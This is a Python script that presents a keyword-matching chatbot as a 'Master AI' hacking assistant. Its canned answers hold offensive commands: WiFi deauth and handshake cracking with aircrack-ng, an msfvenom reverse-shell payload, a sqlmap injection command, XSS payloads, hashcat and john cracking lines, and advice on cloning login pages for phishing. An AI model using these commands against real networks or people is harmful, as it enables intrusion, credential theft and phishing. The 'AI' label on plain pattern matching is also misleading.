#!/usr/bin/env python3
"""
🐺 CYBERWOLF MASTER AI - Complete Hacking Knowledge Base
"""

import sys
from rich.console import Console
from rich.panel import Panel

console = Console()

class MasterAI:
    def __init__(self):
        self.knowledge = {
            'wifi': {
                'patterns': ['wifi', 'wireless', 'aircrack', 'aireplay', 'airodump', 'wpa', 'wpa2'],
                'response': """📡 WIFI HACKING

Recon: sudo airmon-ng start wlan0
Scan: sudo airodump-ng wlan0mon
Capture handshake: sudo airodump-ng -c [CH] --bssid [BSSID] -w capture wlan0mon
Deauth: sudo aireplay-ng -0 5 -a [BSSID] wlan0mon
Crack: aircrack-ng -w wordlist.txt capture-01.cap

⚠️ Only test your own networks!"""
            },
            'phishing': {
                'patterns': ['phish', 'phishing', 'social eng'],
                'response': """🎣 PHISHING

Email: Clone legitimate login pages
SMS: Fake bank alerts, package delivery
QR Code: Generate malicious QR codes
Tools: Social-Engineer Toolkit (SET), GoPhish, Evilginx2
Defense: 2FA, security training, email filtering"""
            },
            'buffer': {
                'patterns': ['buffer', 'overflow', 'bof', 'stack'],
                'response': """💀 BUFFER OVERFLOW

Tools: gdb + pwndbg, Immunity Debugger, msf-pattern
Steps: 1. Fuzz 2. Find offset 3. Control EIP 4. Generate shellcode 5. Exploit
Protections: ASLR, DEP, Stack Canaries"""
            },
            'reverse': {
                'patterns': ['reverse', 'engineering', 'ghidra', 'ida', 'radare2'],
                'response': """🔧 REVERSE ENGINEERING

Tools: Ghidra (free, NSA), IDA Pro (commercial), Radare2 (open source), Binary Ninja
Static Analysis: strings, file, objdump, readelf
Dynamic: gdb, strace, ltrace
Malware: Cuckoo Sandbox, Volatility memory forensics"""
            },
            'mobile': {
                'patterns': ['mobile', 'android', 'ios', 'apk', 'ipa'],
                'response': """📱 MOBILE TESTING

Android: adb, apktool, jadx, frida, objection, MobSF
iOS: ipatool, otool, class-dump, frida-ios-dump
Common issues: insecure storage, hardcoded creds, weak crypto, no SSL pinning"""
            },
            'cloud': {
                'patterns': ['cloud', 'aws', 'azure', 'gcp', 's3'],
                'response': """☁️ CLOUD SECURITY

AWS Tools: ScoutSuite, Prowler, Pacu, CloudMapper
Common issues: public S3 buckets, overly permissive IAM, open security groups
Azure: az cli, ScoutSuite Azure
GCP: gcloud, CloudSploit"""
            },
            'iot': {
                'patterns': ['iot', 'hardware', 'firmware', 'router', 'camera'],
                'response': """🔌 IOT/HARDWARE HACKING

Interfaces: UART (serial console), JTAG/SWD (debugging), SPI/I2C (data)
Tools: binwalk (firmware extraction), flashrom, openocd
Common issues: default credentials, telnet/SSH exposed, hardcoded backdoors"""
            },
            'exploit': {
                'patterns': ['exploit', 'metasploit', 'msf', 'shellcode'],
                'response': """💀 EXPLOIT DEVELOPMENT

Metasploit: msfconsole, search, use exploit, set RHOSTS, run
Shellcode: msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe
Search exploits: searchsploit, exploit-db, CVE databases"""
            },
            'web': {
                'patterns': ['sql', 'injection', 'xss', 'csrf', 'web', 'hack', 'website'],
                'response': """🌐 WEB HACKING

SQL Injection: sqlmap -u "http://target.com/page?id=1" --dbs
XSS: <script>alert('XSS')</script>, <img src=x onerror=alert(1)>
CSRF: Create malicious forms that submit to vulnerable endpoints
Tools: Burp Suite, OWASP ZAP, Nikto, Dirb, Gobuster"""
            },
            'password': {
                'patterns': ['password', 'hash', 'crack', 'john', 'hashcat'],
                'response': """🔐 PASSWORD CRACKING

Hashcat: hashcat -m 1000 -a 0 hash.txt wordlist.txt
John the Ripper: john --format=nt hash.txt
Wordlists: rockyou.txt, SecLists, custom wordlists with crunch"""
            }
        }
    
    def get_response(self, question):
        q = question.lower()
        for topic, data in self.knowledge.items():
            if any(pattern in q for pattern in data['patterns']):
                return data['response']
        return """🐺 I can help with:
- WiFi hacking (aircrack-ng, WPA/WPA2)
- Phishing (email, SMS, QR)
- Buffer overflow exploitation
- Reverse engineering (Ghidra, IDA)
- Mobile testing (Android, iOS)
- Cloud security (AWS, Azure, GCP)
- IoT/Hardware hacking
- Web hacking (SQLi, XSS, CSRF)
- Password cracking (Hashcat, John)

Ask me about any topic!"""

def main():
    console.print("\n[bold green]🐺 CYBERWOLF MASTER AI - Security Assistant[/]\n")
    console.print("[dim]Ask about: wifi, phishing, buffer overflow, reverse engineering, mobile, cloud, iot, exploit, web, password[/]\n")
    
    ai = MasterAI()
    
    while True:
        try:
            user_input = input("You: ")
            if user_input.lower() in ['exit', 'quit']:
                console.print("[yellow]🤖 AI: Stay secure! Goodbye![/]")
                break
            response = ai.get_response(user_input)
            console.print(f"[green]🤖 AI: {response}[/]\n")
        except KeyboardInterrupt:
            console.print("\n[yellow]Goodbye![/]")
            break
        except EOFError:
            break

if __name__ == "__main__":
    main()
